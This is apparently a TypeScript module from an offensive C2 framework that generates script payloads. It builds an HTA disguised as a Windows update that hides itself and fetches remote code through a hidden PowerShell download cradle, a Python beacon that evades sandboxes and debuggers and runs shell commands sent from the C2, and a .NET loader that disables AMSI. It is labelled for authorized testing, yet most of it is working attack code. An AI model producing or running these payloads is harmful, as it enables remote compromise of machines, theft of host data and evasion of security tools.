// ============================================================================
// C2 Framework Lite - Script-Based Payload Templates
// For Authorized Security Testing Only
// ============================================================================

import type { PayloadConfig, GeneratedPayload, EvasionTechnique } from '../types.js';
import { base64Encode, generateUuid } from '../utils/encoding.js';
import { sha256Hash } from '../utils/crypto.js';

/**
 * Script payload options
 */
interface ScriptPayloadOptions {
  type: 'hta-html' | 'python-stager' | 'net-assembly';
  listenerUrl: string;
  evasionTechniques: EvasionTechnique[];
  outputFormat: 'source-code' | 'base64' | 'encrypted';
  staged: boolean;
}

/**
 * Generate HTA/HTML payload
 */
function generateHtaHtml(listenerUrl: string, evasionTechniques: EvasionTechnique[]): string {
  const hasAmsiBypass = evasionTechniques.includes('amsi-bypass');
  const hasAntiDebug = evasionTechniques.includes('anti-debugging');

  return `<html>
<head>
<title>Important Update</title>
<script language="VBScript">
' ============================================================================
' HTA Payload Template - EDUCATIONAL/AUTHORIZED TESTING ONLY
' Technique: T1218.005 - MSHTA execution
' T1027.002 - Obfuscated Files or Information: Encoded/Encoded File
' ============================================================================

Option Explicit

' Self-deletion option (persistence)
Dim objFSO, selfPath
Set objFSO = CreateObject("Scripting.FileSystemObject")
selfPath = Replace(Document.Location.PathName, "%20", " ")

Sub Window_OnLoad
    ' Hide window
    self.MoveTo -32000, -32000
    self.Focus
    
    ' Anti-analysis checks
    ${hasAntiDebug ? `If Not PerformEnvironmentCheck Then
        Document.Write "<html><body><h1>Installation Complete</h1></body></html>"
        Self.Close
    End If` : ''}
    
    ' Execute main payload
    ExecutePayload
End Sub

${hasAntiDebug ? `
Function PerformEnvironmentCheck()
    On Error Resume Next
    
    ' Check for analysis tools
    Dim wmi, procs, proc
    Set wmi = GetObject("winmgmts:\\\\.\\root\\cimv2")
    Set procs = wmi.ExecQuery("Select Name From Win32_Process")
    
    Dim tools(9)
    tools(0) = "wireshark": tools(1) = "procmon": tools(2) = "procexp"
    tools(3) = "x64dbg": tools(4) = "ollydbg": tools(5) = "ida"
    tools(6) = "fiddler": tools(7) = "charles": tools(8) = "processhacker"
    tools(9) = "tcpdump"
    
    For Each proc In procs
        Dim i
        For i = LBound(tools) To UBound(tools)
            If InStr(LCase(proc.Name), tools(i)) > 0 Then
                PerformEnvironmentCheck = False
                Exit Function
            End If
        Next
    Next
    
    PerformEnvironmentCheck = True
End Function
` : ''}

Sub ExecutePayload()
    On Error Resume Next
    
    ' Download and execute stager
    Dim xmlHttp, shell, payload
    Set xmlHttp = CreateObject("MSXML2.XMLHTTP")
    Set shell = CreateObject("WScript.Shell")
    
    ' Primary download method
    xmlHttp.Open "GET", "${listenerUrl}/stage", False
    xmlHttp.Send
    
    If xmlHttp.Status = 200 Then
        payload = xmlHttp.responseText
        
        ${hasAmsiBypass ? `' Attempt AMSI bypass
        Call TryAmsiBypass` : ''}
        
        ' Execute downloaded payload
        ExecuteGlobal payload
    Else
        ' Fallback: PowerShell download cradle
        shell.Run "powershell -NoP -NonI -W Hidden -Command ""IEX(New-Object Net.WebClient).DownloadString('${listenerUrl}/stage')""", 0, False
    End If
End Sub

${hasAmsiBypass ? `
Sub TryAmsiBypass()
    On Error Resume Next
    ' AMSI bypass via COM interface manipulation
    Dim amsiProvider
    Set amsiProvider = GetObject("winmgmts:\\\\.\\root\\Microsoft\\Windows\\Defense:MSFT_MpScan")
    ' Alternative: Memory patching approach would go here
End Sub
` : ''}
</script>

<script language="JScript">
// JavaScript fallback for additional functionality
(function() {
    // Additional anti-analysis in JS
    var startTime = Date.now();
    // Timing check for debuggers
})();
</script>

<HTA:APPLICATION
    ID="UpdateApp"
    APPLICATIONNAME="Windows Update Assistant"
    SINGLEINSTANCE="yes"
    WINDOWSTATE="min"
    ICON="shell32.dll,15"
/>
</head>
<body>
<p>Please wait while updates are installed...</p>
</body>
</html>`;
}

/**
 * Generate Python stager payload
 */
function generatePythonStager(listenerUrl: string, evasionTechniques: EvasionTechnique[]): string {
  const hasEnvKeying = evasionTechniques.includes('environment-keying');
  const hasAntiDebug = evasionTechniques.includes('anti-debugging');

  return `#!/usr/bin/env python3
"""
================================================================================
Python Stager Payload - EDUCATIONAL/AUTHORIZED TESTING ONLY
Technique: T1059.006 - Command and Scripting Interpreter: Python
================================================================================
"""

import os
import sys
import time
import struct
import socket
import subprocess
import threading
import urllib.request
import ssl
import hashlib
import base64
import platform
import ctypes
from typing import Optional, Tuple, Any

# Configuration
C2_HOST = "${listenerUrl.split(':')[0]}"
C2_PORT = int("${listenerUrl.split(':')[1] || '443'}")
SLEEP_TIME = 60
JITTER = 0.25
USE_SSL = True

class AntiAnalysis:
    """Anti-analysis and environment checking utilities"""
    
    @staticmethod
    def check_vm_artifacts() -> bool:
        """Check for common VM indicators"""
        ${hasEnvKeying ? `
        vm_indicators = [
            'vmware', 'vbox', 'qemu', 'virtual', 'xen', 'kvm',
            'VMware', 'VBox', 'QEMU'
        ]
        
        # Check system product name (Linux)
        try:
            with open('/sys/devices/virtual/dmi/id/product_name', 'r') as f:
                product = f.read().lower()
                for indicator in vm_indicators:
                    if indicator in product:
                        return True
        except:
            pass
        
        # Check CPU info
        try:
            with open('/proc/cpuinfo', 'r') as f:
                cpuinfo = f.read().lower()
                if any(x in cpuinfo for x in ['vmware', 'qemu virtual', 'virtualbox']):
                    return True
        except:
            pass
        ` : '# VM check disabled'}
        
        return False
    
    @staticmethod
    def check_debugger() -> bool:
        """Check for debugger presence"""
        ${hasAntiDebug ? `
        # Check for tracer PID (Linux)
        try:
            with open('/proc/self/status', 'r') as f:
                status = f.read()
                for line in status.split('\\n'):
                    if line.startswith('TracerPid:') and line.split(':')[1].strip() != '0':
                        return True
        except:
            pass
        
        # Timing check
        start = time.time()
        time.sleep(0.1)
        elapsed = time.time() - start
        if elapsed > 0.5:  # Significant delay suggests debugger
            return True
        ` : '# Debugger check disabled'}
        
        return False
    
    @staticmethod
    def check_sandbox() -> bool:
        """Check for sandbox environment"""
        # Check for common sandbox usernames
        sandbox_users = ['sandbox', 'virus', 'malware', 'test', 'sample']
        current_user = os.environ.get('USER', os.environ.get('USERNAME', ''))
        
        if current_user.lower() in sandbox_users:
            return True
        
        # Check for analysis tools
        analysis_processes = [
            'wireshark', 'tcpdump', 'strace', 'ltrace', 'gdb',
            'ida', 'ollydbg', 'x64dbg', 'fakenet', 'procmon'
        ]
        
        try:
            result = subprocess.run(['ps', 'aux'], capture_output=True, text=True)
            for proc in analysis_processes:
                if proc.lower() in result.stdout.lower():
                    return True
        except:
            pass
        
        return False


class Beacon:
    """Main beacon class for C2 communication"""
    
    def __init__(self):
        self.running = True
        self.session_id = self._generate_session_id()
        self.socket: Optional[socket.socket] = None
    
    def _generate_session_id(self) -> str:
        """Generate unique session identifier"""
        import uuid
        return str(uuid.uuid4())
    
    def gather_metadata(self) -> dict:
        """Collect system information for initial beacon"""
        meta = {
            'session_id': self.session_id,
            'pid': os.getpid(),
            'ppid': os.getppid(),
            'user': os.environ.get('USER', os.environ.get('USERNAME', 'unknown')),
            'hostname': socket.gethostname(),
            'platform': platform.platform(),
            'arch': platform.machine(),
            'python_version': platform.python_version(),
            'cwd': os.getcwd(),
            'home': os.path.expanduser('~'),
        }
        
        # OS-specific info
        if os.name == 'posix':
            meta.update({
                'uid': os.getuid(),
                'gid': os.getgid(),
            })
        
        # Network interfaces
        try:
            meta['interfaces'] = self._get_interfaces()
        except:
            meta['interfaces'] = []
        
        return meta
    
    def _get_interfaces(self) -> list:
        """Get network interface information"""
        interfaces = []
        try:
            import netifaces
            for iface in netifaces.interfaces():
                addrs = netifaces.ifaddresses(iface)
                if netifaces.AF_INET in addrs:
                    for addr in addrs[netifaces.AF_INET]:
                        interfaces.append({
                            'name': iface,
                            'ip': addr['addr'],
                            'netmask': addr.get('netmask')
                        })
        except ImportError:
            # Fallback: use socket
            hostname = socket.gethostname()
            ip = socket.gethostbyname(hostname)
            interfaces.append({'name': 'default', 'ip': ip})
        
        return interfaces
    
    def connect(self) -> bool:
        """Establish connection to C2 server"""
        try:
            self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            
            if USE_SSL:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                self.socket = ctx.wrap_socket(self.socket, server_hostname=C2_HOST)
            
            self.socket.connect((C2_HOST, C2_PORT))
            return True
        except Exception as e:
            print(f"[!] Connection failed: {e}")
            return False
    
    def send_data(self, data: bytes) -> bool:
        """Send data to C2 server"""
        try:
            length = struct.pack('>I', len(data))
            self.socket.sendall(length + data)
            return True
        except Exception as e:
            print(f"[!] Send failed: {e}")
            return False
    
    def recv_data(self) -> Optional[bytes]:
        """Receive data from C2 server"""
        try:
            # Receive length prefix
            length_bytes = self.socket.recv(4)
            if not length_bytes:
                return None
            length = struct.unpack('>I', length_bytes)[0]
            
            # Receive data
            data = b''
            while len(data) < length:
                chunk = self.socket.recv(min(length - len(data), 4096))
                if not chunk:
                    return None
                data += chunk
            
            return data
        except Exception as e:
            print(f"[!] Receive failed: {e}")
            return None
    
    def execute_command(self, cmd: str) -> Tuple[int, str]:
        """Execute shell command and return result"""
        try:
            result = subprocess.run(
                cmd, shell=True,
                capture_output=True, text=True,
                timeout=300
            )
            output = result.stdout + result.stderr
            return result.returncode, output
        except subprocess.TimeoutExpired:
            return -1, "Command timed out"
        except Exception as e:
            return -1, str(e)
    
    def run(self):
        """Main beacon loop"""
        backoff = 1
        
        while self.running:
            # Environment checks
            if has_env_check := (AntiAnalysis.check_vm_artifacts() or 
                                  AntiAnalysis.check_sandbox()):
                print("[*] Environment check failed, exiting")
                time.sleep(3600)  # Sleep for extended period
                continue
            
            # Attempt connection
            if not self.connect():
                print(f"[*] Connection failed, retrying in {backoff}s...")
                time.sleep(backoff)
                backoff = min(backoff * 2, 300)  # Max 5 minute backoff
                continue
            
            backoff = 1  # Reset backoff on successful connection
            
            # Send initial metadata
            import json
            metadata = json.dumps(self.gather_metadata())
            self.send_data(metadata.encode())
            
            # Command loop
            try:
                while self.running:
                    # Receive task
                    data = self.recv_data()
                    if data is None:
                        break
                    
                    task = json.loads(data.decode())
                    
                    # Handle task types
                    if task.get('type') == 'cmd':
                        rc, output = self.execute_command(task['command'])
                        response = json.dumps({'task_id': task['id'], 'rc': rc, 'output': output})
                        self.send_data(response.encode())
                    
                    elif task.get('type') == 'exit':
                        self.running = False
                        break
                    
                    elif task.get('type') == 'sleep':
                        SLEEP_TIME = task.get('interval', 60)
                    
                    # Sleep with jitter
                    import random
                    jitter_time = SLEEP_TIME * (1 - JITTER/2 + random.random() * JITTER)
                    time.sleep(jitter_time)
                
            except Exception as e:
                print(f"[!] Error in command loop: {e}")
            
            finally:
                try:
                    self.socket.close()
                except:
                    pass


def main():
    """Entry point"""
    print("[*] Starting Python beacon...")
    
    # Initial environment check
    if AntiAnalysis.check_vm_artifacts():
        print("[!] VM detected, exiting")
        sys.exit(1)
    
    # Create and run beacon
    beacon = Beacon()
    
    try:
        beacon.run()
    except KeyboardInterrupt:
        print("\\n[*] Exiting...")
    except Exception as e:
        print(f"[!] Fatal error: {e}")


if __name__ == '__main__':
    main()
`;
}

/**
 * Generate .NET assembly loader payload
 */
function generateNetAssembly(listenerUrl: string, evasionTechniques: EvasionTechnique[]): string {
  const hasAmsiBypass = evasionTechniques.includes('amsi-bypass');
  const hasEtwBypass = evasionTechniques.includes('etw-bypass');

  return `using System;
using System.Runtime.InteropServices;
using System.Reflection;
using System.IO;
using System.Net;
using System.Text;
using System.Threading;

/*
================================================================================
.NET Assembly Loader - EDUCATIONAL/AUTHORIZED TESTING ONLY
Technique: T1059.007 - Command and Scripting Interpreter: JavaScript/JScript
         T1127.001 - Execution through Module Load
================================================================================
*/

namespace LegitimateNamespace
{
    public class LegitimateClass
    {
        // P/Invoke declarations
        [DllImport("kernel32.dll")]
        static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll")]
        static extern bool VirtualProtect(IntPtr lpAddress, uint dwSize, uint flNewProtect, out uint lpflOldProtect);

        [DllImport("kernel32.dll")]
        static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, out uint lpThreadId);

        [DllImport("kernel32.dll")]
        static extern uint WaitForSingleObject(IntPtr handle, uint milliseconds);

        [DllImport("kernel32.dll")]
        static extern IntPtr GetModuleHandle(string moduleName);

        [DllImport("kernel32.dll")]
        static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

        // Configuration
        private const string C2_URL = "${listenerUrl}";
        private const int SLEEP_INTERVAL = 60000;
        private const int JITTER_PERCENT = 25;

        // AMSI-related imports
        ${hasAmsiBypass ? `
        [DllImport("amsi.dll")]
        static extern int AmsiInitialize(string appName, out IntPtr amsiContext);

        [DllImport("amsi.dll")]
        static extern int AmsiUninitialize(IntPtr amsiContext);

        [DllImport("amsi.dll")]
        static extern int AmsiScanBuffer(IntPtr amsiContext, IntPtr buffer, uint length, string contentName, IntPtr session, out int result);
        ` : ''}

        public static void Main(string[] args)
        {
            // Entry point - looks like normal application
            Console.WriteLine("Application initializing...");
            
            // Perform initialization
            Initialize();
            
            // Run main logic in background thread
            var thread = new Thread(BeaconLoop);
            thread.IsBackground = true;
            thread.Start();

            // Keep alive or perform legitimate-looking work
            KeepAlive();
        }

        static void Initialize()
        {
            ${hasAmsiBypass ? `
            // AMSI Bypass - T1562.001
            try
            {
                var amsiModule = typeof(string).Assembly.GetType("System.Management.Automation.AmsiUtils");
                if (amsiModule != null)
                {
                    var field = amsiModule.GetField("amsiInitFailed", BindingFlags.NonPublic | BindingFlags.Static);
                    if (field != null)
                        field.SetValue(null, true);
                }
            }
            catch { }
            ` : ''}

            ${hasEtwBypass ? `
            // ETW Bypass - T1562.006
            try
            {
                var etwType = typeof(string).Assembly.GetType("System.Diagnostics.Tracing.EventSource");
                if (etwType != null)
                {
                    var etwHelper = etwType.GetMethod("SendCommand", BindingFlags.NonPublic | BindingFlags.Static);
                    // Disable ETW command processing
                }
            }
            catch { }
            ` : ''}
        }

        static void BeaconLoop()
        {
            Random rng = new Random();
            int backoff = 1;

            while (true)
            {
                try
                {
                    // Connect to C2
                    using (var client = new WebClient())
                    {
                        client.Headers.Add("User-Agent", GetUserAgent());
                        
                        // Send heartbeat/check-in
                        var metadata = GatherMetadata();
                        var response = client.UploadData(C2_URL + "/beacon", Encoding.UTF8.GetBytes(metadata));
                        
                        // Process tasks
                        ProcessTasks(response);
                    }

                    backoff = 1; // Reset backoff
                }
                catch (Exception ex)
                {
                    // Exponential backoff
                    Thread.Sleep(backoff * 1000);
                    backoff = Math.Min(backoff * 2, 300);
                    continue;
                }

                // Sleep with jitter
                int jitter = rng.Next(-JITTER_PERCENT, JITTER_PERCENT + 1);
                int sleepTime = SLEEP_INTERVAL + (SLEEP_INTERVAL * jitter / 100);
                Thread.Sleep(sleepTime);
            }
        }

        static string GatherMetadata()
        {
            // Collect system information
            var sb = new StringBuilder();
            sb.Append($"{{");
            sb.Append($"\"pid\":{Process.GetCurrentProcess().Id},");
            sb.Append($"\"user\":\"{Environment.UserName}\",");
            sb.Append($"\"domain\":\"{Environment.UserDomainName}\",");
            sb.Append($"\"host\":\"{Environment.MachineName}\",");
            sb.Append($"\"os\":\"{Environment.OSVersion}\",");
            sb.Append($"\"arch\":\"{Environment.Is64BitOperatingSystem}\",");
            sb.Append($"\"dir\":\"{Environment.CurrentDirectory}\"");
            sb.Append("}}");
            return sb.ToString();
        }

        static void ProcessTasks(byte[] taskData)
        {
            // Parse and execute tasks from C2
            var taskJson = Encoding.UTF8.GetString(taskData);
            // Task execution logic here
        }

        static string GetUserAgent()
        {
            var agents = new[]
            {
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Mozilla/5.0 (Windows NT 10.0; WOW64; Trident/7.0)",
                "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1)"
            };
            return agents[new Random().Next(agents.Length)];
        }

        static void KeepAlive()
        {
            // Keep process running, look legitimate
            while (true)
            {
                Thread.Sleep(60000);
            }
        }
    }
}
`;
}

/**
 * Generate script-based payload
 */
export async function generateScriptPayload(config: PayloadConfig): Promise<GeneratedPayload> {
  const options: ScriptPayloadOptions = {
    type: config.type as ScriptPayloadOptions['type'],
    listenerUrl: config.listenerUrl || 'http://10.0.0.5:8080',
    evasionTechniques: config.evasionTechniques || [],
    outputFormat: (config.outputFormat || 'source-code') as ScriptPayloadOptions['outputFormat'],
    staged: config.staged
  };

  let rawPayload: string;

  switch (options.type) {
    case 'hta-html':
      rawPayload = generateHtaHtml(options.listenerUrl, options.evasionTechniques);
      break;
    case 'python-stager':
      rawPayload = generatePythonStager(options.listenerUrl, options.evasionTechniques);
      break;
    case 'net-assembly':
      rawPayload = generateNetAssembly(options.listenerUrl, options.evasionTechniques);
      break;
    default:
      rawPayload = generateHtaHtml(options.listenerUrl, options.evasionTechniques);
  }

  // Encode payload
  let encodedPayload: string;
  let commandToExecute: string;

  switch (options.outputFormat) {
    case 'base64':
      encodedPayload = base64Encode(rawPayload);
      commandToExecute = `echo ${encodedPayload} | base64 -d > payload && ./payload`;
      break;
    case 'encrypted':
      encodedPayload = base64Encode(rawPayload); // Simplified
      commandToExecute = `# Encrypted payload - requires decryption key`;
      break;
    case 'source-code':
    default:
      encodedPayload = rawPayload;
      commandToExecute = options.type === 'hta-html' 
        ? `mshta.exe http://${options.listenerUrl}/payload.hta`
        : options.type === 'python-stager'
        ? `python3 payload.py`
        : `dotnet payload.dll`;
      break;
  }

  const checksum = await sha256Hash(encodedPayload);

  // MITRE techniques
  const mitreTechniques: string[] = [];
  if (options.type === 'hta-html') mitreTechniques.push('T1218.005', 'T1027.002');
  if (options.type === 'python-stager') mitreTechniques.push('T1059.006');
  if (options.type === 'net-assembly') mitreTechniques.push('T1059.007', 'T1127.001');
  if (options.evasionTechniques.includes('amsi-bypass')) mitreTechniques.push('T1562.001');
  if (options.evasionTechniques.includes('etw-bypass')) mitreTechniques.push('T1562.006');

  return {
    payloadId: `${options.type.substring(0, 3)}-${generateUuid().substring(0, 8)}`,
    type: options.type,
    platform: config.platform || 'cross-platform',
    architecture: config.architecture || 'x64',
    listener: options.listenerUrl,
    outputFormat: options.outputFormat,
    payload: encodedPayload,
    commandToExecute,
    mitreTechniques: [...new Set(mitreTechniques)],
    indicators: [
      `${options.type.toUpperCase()} script execution`,
      'Network connection to C2 server',
      options.type === 'hta-html' ? 'MSHTA process creation' : '',
      options.type === 'python-stager' ? 'Python interpreter execution' : ''
    ].filter(Boolean),
    warnings: [
      '⚠️ AUTHORIZED USE ONLY',
      'Script payloads may be intercepted by security products',
      'Test in isolated environment only',
      options.type === 'hta-html' ? 'HTA files require user interaction' : ''
    ].filter(Boolean),
    size: new Blob([encodedPayload]).size,
    checksum
  };
}

/**
 * Get script payload templates
 */
export function getScriptTemplates(): Array<{
  id: string;
  name: string;
  type: string;
  platforms: string[];
  description: string;
  mitreTechniques: string[];
}> {
  return [
    {
      id: 'script-hta',
      name: 'HTA Application',
      type: 'hta-html',
      platforms: ['windows'],
      description: 'HTML Application with embedded VBScript/JS',
      mitreTechniques: ['T1218.005', 'T1027.002', 'T1059.005']
    },
    {
      id: 'script-python',
      name: 'Python Stager',
      type: 'python-stager',
      platforms: ['windows', 'linux', 'macos'],
      description: 'Cross-platform Python beacon script',
      mitreTechniques: ['T1059.006', 'T1071.001']
    },
    {
      id: 'script-dotnet',
      name: '.NET Assembly Loader',
      type: 'net-assembly',
      platforms: ['windows'],
      description: '.NET assembly with shellcode loading capability',
      mitreTechniques: ['T1059.007', 'T1127.001', 'T1055.003']
    }
  ];
}
